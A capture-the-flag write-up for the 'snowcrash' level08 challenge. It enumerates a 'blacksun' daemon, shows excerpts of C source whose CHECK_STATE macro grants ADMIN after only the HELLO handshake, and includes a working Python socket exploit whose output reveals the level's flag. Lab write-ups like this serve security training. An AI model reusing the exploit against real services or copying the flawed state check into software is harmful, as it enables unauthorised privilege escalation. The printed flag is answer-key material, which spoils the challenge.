# LEVEL08

## 1. Investigation of the user 'level08' and find all the files owned by the user 'flag08' and the group 'blacksun'.


```bash
level08@snowcrash:~$ id
uid=1009(level08) gid=1011(level08) groups=1011(level08),1001(levelgroup),4007(blacksun)
level08@snowcrash:~$ find / -user flag08 2>/dev/null 
/run/blacksun
/run/blacksun/blacksun.sock
/proc/557
...
/sys/fs/cgroup/system.slice/blacksun.service/memory.pressure
/home/flag08
/etc/blacksun
/opt/snowcrash/level08/blacksun
level08@snowcrash:~$ find / -group blacksun 2>/dev/null 
/run/blacksun
/run/blacksun/blacksun.sock
/proc/557
...
/sys/fs/cgroup/system.slice/blacksun.service/memory.pressure
/opt/snowcrash/level08/blacksun
```

## 2. Check processes

```bash
level08@snowcrash:~$ ps -f -g blacksun
UID          PID    PPID  C STIME TTY          TIME CMD
flag08       557       1  0 10:53 ?        00:00:00 /opt/snowcrash/level08/blacksun
level08@snowcrash:~$ systemctl cat blacksun.service 
# /etc/systemd/system/blacksun.service
[Unit]
Description=Snow Crash level08 — Black Sun protocol daemon
After=network.target

[Service]
RuntimeDirectory=blacksun
RuntimeDirectoryMode=0770
Type=simple
User=flag08
Group=blacksun
ExecStart=/opt/snowcrash/level08/blacksun
Restart=on-failure
RestartSec=5
StandardOutput=journal
StandardError=journal

# Drop all capabilities except those needed for socket operations
AmbientCapabilities=
CapabilityBoundingSet=

[Install]
WantedBy=multi-user.target
```

## 3. Inspect blacksun.c

```bash
level08@snowcrash:~$ ll /opt/snowcrash/level08
total 40
drwxr-xr-x  2 root   root      4096 Jun  9  2026 ./
drwxr-xr-x 18 root   root      4096 Jun  9  2026 ../
-rwxr-x---  1 flag08 blacksun 17392 Jun  9  2026 blacksun*
-rw-r-----  1 root   level08  11736 Jun  9  2026 blacksun.c
level08@snowcrash:~$ cat /opt/snowcrash/level08/blacksun.c
...
/* ── binary protocol header ───────────────────────────────────── */
typedef union {
    uint8_t raw[8];
    struct {
        uint8_t  version : 3;
        uint8_t  state   : 2;
        uint8_t  cmd     : 3;
        uint32_t length;          /* payload length, little-endian  */
        uint16_t checksum;        /* simple XOR-16 over payload      */
    } __attribute__((packed)) fields;
} msg_header_t;
...
/* Fletcher-16 checksum variant */
static __attribute__((always_inline)) inline uint16_t
compute_checksum(const uint8_t * restrict buf, uint32_t len)
{
    uint16_t acc = 0;
    for (uint32_t i = 0; i < len; i++)
        acc ^= (uint16_t)buf[i] ^ (uint16_t)(i & 0xFFu);
    return acc;
}
...
/*
 * CHECK_STATE — verify that the connection is in the required state
 * before processing a command.  ADMIN commands require the session
 * to have passed the initial authentication handshake.
 */
#define CHECK_STATE(ctx, required)                                      \
    ( ((required) == STATE_ADMIN)                                       \
        ? ((ctx)->state >= STATE_AUTH)                                  \
        : ((ctx)->state == (required)) )
...
static void handle_connection(int cfd)
        else if (cmd == CMD_HELLO) {
            if (UNLIKELY(ctx.state != STATE_INIT)) {
                handle_error(&ctx, "CMD_HELLO invalid in current state");
                continue;
            }
            if (UNLIKELY(plen < 2)) {
                handle_error(&ctx, "CMD_HELLO: payload too short");
                continue;
            }
            uint16_t magic;
            memcpy(&magic, payload, 2);
            if (UNLIKELY(magic != MAGIC_HELLO)) {
                handle_error(&ctx, "CMD_HELLO: bad magic");
                continue;
            }
            ctx.state = STATE_AUTH;
            const char ok[] = "HELLO OK\n";
            (void)write(cfd, ok, sizeof(ok) - 1);
        }
...
```

## 4. Creat blacksun_exploit.py 

```bash
level08@snowcrash:~$ which python3
/usr/bin/python3
level08@snowcrash:~$ ll /run/blacksun/blacksun.sock 
srw-rw---- 1 flag08 blacksun 0 Dec 30 11:55 /run/blacksun/blacksun.sock=
level08@snowcrash:~$ cat > /tmp/blacksun_exploit.py << 'EOF'
import socket
import struct

SOCK_PATH = "/run/blacksun/blacksun.sock"

CMD_HELLO = 0
CMD_AUTH  = 1
CMD_ADMIN = 2
MAGIC_HELLO = 0xDEAD

def checksum(buf):
    acc = 0
    for i, b in enumerate(buf):
        acc ^= b ^ (i & 0xFF)
    return acc & 0xFFFF

def build_header(version, state, cmd, length, chksum):
    b0 = (version & 0x7) | ((state & 0x3) << 3) | ((cmd & 0x7) << 5)
    return bytes([b0]) + struct.pack("<I", length) + struct.pack("<H", chksum) + b'\x00'

def send_msg(sock, cmd, payload=b""):
    chk = checksum(payload) if payload else 0
    hdr = build_header(1, 0, cmd, len(payload), chk)
    sock.sendall(hdr + payload)

def recv_resp(sock):
    try:
        sock.settimeout(3)
        return sock.recv(4096)
    except socket.timeout:
        return b""

s = socket.socket(socket.AF_UNIX, socket.SOCK_STREAM)
s.connect(SOCK_PATH)

hello_payload = struct.pack("<H", MAGIC_HELLO)
send_msg(s, CMD_HELLO, hello_payload)
print("HELLO ->", recv_resp(s))

send_msg(s, CMD_ADMIN, b"")
print("ADMIN ->", recv_resp(s))

s.close()
EOF
level08@snowcrash:~$ python3 /tmp/blacksun_exploit.py 
HELLO -> b'HELLO OK\n'
ADMIN -> b'ACCESS GRANTED\nFLAG=s5cAhoAfNT9GrgqykhZavyBg9\n'
```
